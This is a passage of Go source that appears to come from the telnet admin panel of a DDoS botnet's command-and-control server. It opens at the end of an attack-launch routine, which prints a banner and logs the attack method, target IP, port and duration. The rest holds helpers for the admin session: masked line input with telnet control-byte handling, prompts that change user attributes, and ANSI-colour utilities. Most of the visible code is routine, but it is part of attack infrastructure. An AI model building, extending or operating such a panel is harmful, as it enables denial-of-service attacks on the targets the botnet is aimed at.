							fmt.Sprintf("   \033[38;5;125m║\x1b[39m \x1b[38;5;231mDate \x1b[39m\033[38;5;125m······· \x1b[38;5;231m[ \x1b[39m\033[38;5;125m%s \x1b[38;5;231m]\r\n", time.Now().Format("2006-01-02 15:04:05")),
							fmt.Sprintf("   \033[38;5;125m║\x1b[39m \x1b[38;5;231mSender \x1b[39m\033[38;5;125m····· \x1b[38;5;231m[ \x1b[39m\033[38;5;125m%s \x1b[38;5;231m]\r\n", username),
							"\r\n",
						}

						for _, line := range lines {
							this.conn.Write([]byte(line))
							time.Sleep(30 * time.Millisecond)
						}

						LogAdminAttack(username, this.conn.RemoteAddr().String(), methodName, targetIP, port, atk.Duration, "success", "")
					}
				}
			}
		}
	}
}

func (this *Admin) ReadLine(masked bool) (string, error) {
	buf := make([]byte, 1024)
	bufPos := 0

	for {
		if bufPos >= len(buf) {
			this.conn.Write([]byte("\r\n"))
			return string(buf[:bufPos]), nil
		}

		n, err := this.conn.Read(buf[bufPos : bufPos+1])
		if err != nil || n != 1 {
			return "", err
		}
		if buf[bufPos] == '\xFF' {
			if bufPos+2 >= len(buf) {
				return string(buf[:bufPos]), nil
			}
			n, err := this.conn.Read(buf[bufPos : bufPos+2])
			if err != nil || n != 2 {
				return "", err
			}
			bufPos--
		} else if buf[bufPos] == '\x7F' || buf[bufPos] == '\x08' {
			if bufPos > 0 {
				this.conn.Write([]byte("\b \b"))
				bufPos--
			}
			bufPos--
		} else if buf[bufPos] == '\r' || buf[bufPos] == '\t' || buf[bufPos] == '\x09' {
			bufPos--
		} else if buf[bufPos] == '\n' || buf[bufPos] == '\x00' {
			this.conn.Write([]byte("\r\n"))
			return string(buf[:bufPos]), nil
		} else if buf[bufPos] == 0x03 {
			this.conn.Write([]byte("^C\r\n"))
			return "", nil
		} else {
			if buf[bufPos] == '\x1B' {
				if bufPos+1 >= len(buf) {
					return string(buf[:bufPos]), nil
				}
				buf[bufPos] = '^'
				this.conn.Write([]byte(string(buf[bufPos])))
				bufPos++
				buf[bufPos] = '['
				this.conn.Write([]byte(string(buf[bufPos])))
			} else if masked {
				this.conn.Write([]byte("*"))
			} else {
				this.conn.Write([]byte(string(buf[bufPos])))
			}
		}
		bufPos++
	}
}

func (this *Admin) modifyNumericalAttribute(attributeName string, currentValue int, updateFunc func(int) error) {
	this.conn.Write([]byte(fmt.Sprintf("Current %s: %d\r\n", attributeName, currentValue)))
	this.conn.Write([]byte(fmt.Sprintf("Enter new %s: ", attributeName)))
	newValueStr, err := this.ReadLine(false)
	if err != nil {
		return
	}
	newValue, err := strconv.Atoi(newValueStr)
	if err != nil {
		this.conn.Write([]byte("\x1b[48;5;231m \033[38;5;125mInvalid input, must be an integer \033[0m\x1b[1;37m\r\n"))
		return
	}
	this.conn.Write([]byte(fmt.Sprintf("Set %s to %d? (y/n): ", attributeName, newValue)))
	confirm, err := this.ReadLine(false)
	if err != nil {
		return
	}
	if confirm == "y" {
		err = updateFunc(newValue)
		if err != nil {
			this.conn.Write([]byte("\x1b[48;5;231m \033[38;5;125mError updating: " + err.Error() + "\r\n"))
		} else {
			this.conn.Write([]byte("Updated successfully\r\n"))
		}
	} else {
		this.conn.Write([]byte("\x1b[48;5;231m \033[38;5;125mCancelled \033[0m\x1b[1;37m\r\n"))
	}
}

func (this *Admin) toggleBooleanAttribute(attributeName string, currentValue int, updateFunc func(int) error) {
	currentStr := "No"
	if currentValue == 1 {
		currentStr = "Yes"
	}
	this.conn.Write([]byte(fmt.Sprintf("Current %s: %s\r\n", attributeName, currentStr)))
	this.conn.Write([]byte("Toggle? (y/n): "))
	toggle, err := this.ReadLine(false)
	if err != nil {
		return
	}
	if toggle == "y" {
		newValue := 1 - currentValue
		newStr := "Yes"
		if newValue == 0 {
			newStr = "No"
		}
		this.conn.Write([]byte(fmt.Sprintf("Set %s to %s? (y/n): ", attributeName, newStr)))
		confirm, err := this.ReadLine(false)
		if err != nil {
			return
		}
		if confirm == "y" {
			err = updateFunc(newValue)
			if err != nil {
				this.conn.Write([]byte("\x1b[48;5;231m \033[38;5;125mError updating: " + err.Error() + " \033[0m\x1b[1;37m\r\n"))
			} else {
				this.conn.Write([]byte("Updated successfully\r\n"))
			}
		} else {
			this.conn.Write([]byte("\x1b[48;5;231m \033[38;5;125mCancelled \033[0m\x1b[1;37m\r\n"))
		}
	} else {
		this.conn.Write([]byte("\x1b[48;5;231m \033[38;5;125mCancelled \033[0m\x1b[1;37m\r\n"))
	}
}

func stripAnsi(str string) string {
	return ansiRegex.ReplaceAllString(str, "")
}

func ansiPadRight(str string, length int) string {
	plain := stripAnsi(str)
	padding := length - len(plain)
	if padding > 0 {
		return str + strings.Repeat(" ", padding)
	}
	return str
}
